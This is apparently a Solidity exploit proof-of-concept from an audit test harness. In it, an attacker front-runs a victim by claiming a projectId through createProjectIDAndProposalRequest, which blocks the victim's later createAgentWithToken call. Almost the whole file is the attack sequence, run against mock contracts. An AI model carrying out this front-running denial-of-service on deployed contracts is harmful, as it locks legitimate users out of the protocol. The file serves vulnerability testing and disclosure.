// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_295_L09_r2 is ExhibitHarness {
    bytes32 internal constant PID_A = bytes32(uint256(0xA1));
    bytes32 internal constant PID_B = bytes32(uint256(0xB2));
    string internal constant PROPOSAL = "base64Proposal";
    string internal constant REC = "base64RecParam";
    string internal constant URL = "https://server.example";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xBEEF);
        address victim1 = address(0x1001);
        address victim2 = address(0x1002);

        _attacker(attacker);
        _victim(victim1);
        _victim(victim2);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();
        _fundAndApprove(victim1);
        _fundAndApprove(victim2);

        // Legitimate agent creation for a fresh projectId must succeed.
        bytes memory dataA = _agentCreationCalldata(PID_A);
        vm.prank(victim1);
        bool okBefore = _probe("agentCreationProjectId", address(blueprint), dataA);
        assertTrue(okBefore, "legitimate agent creation before attack failed");

        // Attacker occupies the victim's projectId namespace via a different entry point.
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(PID_B, REC, URL);

        // Victim's fresh agent creation for that projectId is now blocked.
        bytes memory dataB = _agentCreationCalldata(PID_B);
        vm.prank(victim2);
        bool okAfter = _probe("agentCreationProjectId", address(blueprint), dataB);
        assertFalse(okAfter, "victim agent creation should be blocked by projectId occupation");

        _impact("dos_blocked", 1);
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundAndApprove(address user) private {
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _agentCreationCalldata(bytes32 projectId) private view returns (bytes memory) {
        return abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithToken(bytes32,string,address,string,address)")),
            projectId,
            PROPOSAL,
            address(0),
            URL,
            address(mockToken)
        );
    }
}
